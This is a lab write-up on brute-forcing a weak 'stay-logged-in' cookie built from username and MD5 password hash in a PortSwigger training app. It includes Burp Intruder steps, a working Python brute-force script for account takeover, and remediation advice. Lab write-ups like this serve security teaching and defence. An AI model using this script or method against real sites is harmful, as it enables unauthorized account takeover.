# Brute-Forcing a Stay-Logged-In Cookie

**Lab:** PortSwigger Web Security Academy — Authentication — Other Mechanisms
**Difficulty:** Practitioner
**Category:** Authentication / Weak Persistent Login Cookie

---

## Problem

The application offers a "Stay logged in" option at login. Selecting it sets a persistent
`stay-logged-in` cookie so the user remains authenticated across browser sessions, without
re-entering credentials.

If this cookie is constructed from predictable or weakly-hashed components (e.g. a username
and a hash of the password with no server-side secret/salt), an attacker who can guess the
victim's password can forge a valid cookie for that user — without ever submitting a login
request, and therefore without triggering typical login-attempt protections (lockouts, rate
limiting on `/login`).

The goal of this lab is to brute-force Carlos's `stay-logged-in` cookie and access his
`/my-account` page.

---

## Discovery / Exploitation

1. Logged in as `wiener:peter` with **Stay logged in** checked, and intercepted the response
   in Burp. A `stay-logged-in` cookie was set.

2. Decoded the cookie value from Base64 in Burp's Inspector panel:

   ```
   wiener:51dc30ddc473d43a6011e9ebba6ca770
   ```

   The second part is 32 hex characters — the length and charset of an MD5 hash. Hashing my
   own password (`peter`) with MD5 produced the exact same hash, confirming the cookie format:

   ```
   stay-logged-in = base64( username + ":" + md5(password) )
   ```

3. This means the cookie can be **forged offline** for any user whose password is known or
   guessable — no interaction with `/login` is required at all, so there's nothing to rate-limit.

4. Logged out, captured the resulting `GET /my-account?id=wiener` request (sent with an old/
   invalid cookie), and sent it to Burp Intruder.

5. Set the `stay-logged-in` cookie value as the payload position, and added **Payload
   Processing** rules, applied in order:
   1. **Hash → MD5** (hashes the raw candidate password)
   2. **Add prefix → `wiener:`**
   3. **Encode → Base64-encode**

   This turns each plaintext candidate into a ready-to-use cookie, entirely within Intruder,
   without writing a custom script for the sanity-check pass.

6. Added a **Grep - Match** rule for the string `Update email`, which only appears on an
   authenticated `/my-account` page. Ran the attack with my own password as the single payload
   to confirm the pipeline worked — it returned a match, proving the Hash → Prefix → Base64
   rule chain produces a valid cookie.

7. Switched the attack to the real target:
   - Removed my password, loaded the [candidate password list](https://portswigger.net/web-security/authentication/auth-lab-passwords)
   - Changed `id=wiener` → `id=carlos` in the request line
   - Changed the prefix rule to `carlos:`
   - Re-ran the attack

8. Exactly one response came back flagged with `Update email` — that payload's processed value
   is Carlos's valid `stay-logged-in` cookie.

I also wrote a standalone Python version to reproduce the attack outside Burp Intruder, driving
requests through Burp as an HTTP proxy for visibility:

```python
import sys
import hashlib
import base64

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

PROXIES = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}


def access_carlos_account(url, password_file='password.txt'):
    print("(+) brute forcing carlos's password...")

    with open(password_file, 'r') as f:
        passwords = [line.rstrip('\r\n') for line in f if line.strip()]

    session = requests.Session()
    myaccount_url = url.rstrip('/') + "/my-account"

    for pwd in passwords:
        md5_hash = hashlib.md5(pwd.encode('utf-8')).hexdigest()
        raw_cookie = f"carlos:{md5_hash}"
        encoded_cookie = base64.b64encode(raw_cookie.encode('utf-8')).decode('utf-8')

        cookies = {'stay-logged-in': encoded_cookie}

        resp = session.get(
            myaccount_url,
            params={'id': 'carlos'},
            cookies=cookies,
            verify=False,
            proxies=PROXIES,
        )

        if "Update email" in resp.text or "logout" in resp.text.lower():
            print(f"(+) carlos's password is: {pwd}")
            print(f"(+) stay-logged-in cookie: {encoded_cookie}")
            return

    print("(-) could not find carlos's password")


def main():
    if len(sys.argv) != 2:
        print(f"(+) Usage: {sys.argv[0]} <base_url>")
        sys.exit(1)

    access_carlos_account(sys.argv[1])


if __name__ == "__main__":
    main()
```

**Note:** this script runs sequentially, so it's noticeably slower than Burp Intruder on
larger password lists. Fine for the lab's short candidate list; a real-world assessment
would want threading (`concurrent.futures.ThreadPoolExecutor`) or async requests.

---

## Proof of Concept

1. Base64-decode the cookie Intruder flagged to get `carlos:<md5-hash-of-his-password>`.
2. Set this as the `stay-logged-in` cookie value (Base64-encoded) in the browser or Burp.
3. Request `GET /my-account?id=carlos`.
4. The page loads in an authenticated state, with an **Update email** button visible —
   confirming full account takeover of Carlos's account, achieved purely by forging a
   cookie offline.

---

## Remediation

- Never derive a persistent/"remember me" cookie deterministically from data an attacker
  can guess or enumerate (username + hash of password). Two users should never be able to
  independently compute each other's valid token.
- Use a **long, cryptographically random token** (e.g. 128+ bits from a CSPRNG) stored
  server-side (in a database) and mapped to the user's session — the cookie itself should
  carry no information that can be reconstructed from a password guess.
- Hash the token before storing it server-side (so a database leak doesn't hand out valid
  tokens directly), and compare using a constant-time comparison.
- Rotate/invalidate the stay-logged-in token on logout, password change, and after a
  fixed expiry — unlike this lab's cookie, which only "expires" when the password changes.
- Rate-limit and monitor repeated failed authentication attempts against `/my-account` or
  equivalent endpoints, since this attack bypasses `/login` entirely and would otherwise go
  unnoticed by login-focused defenses.
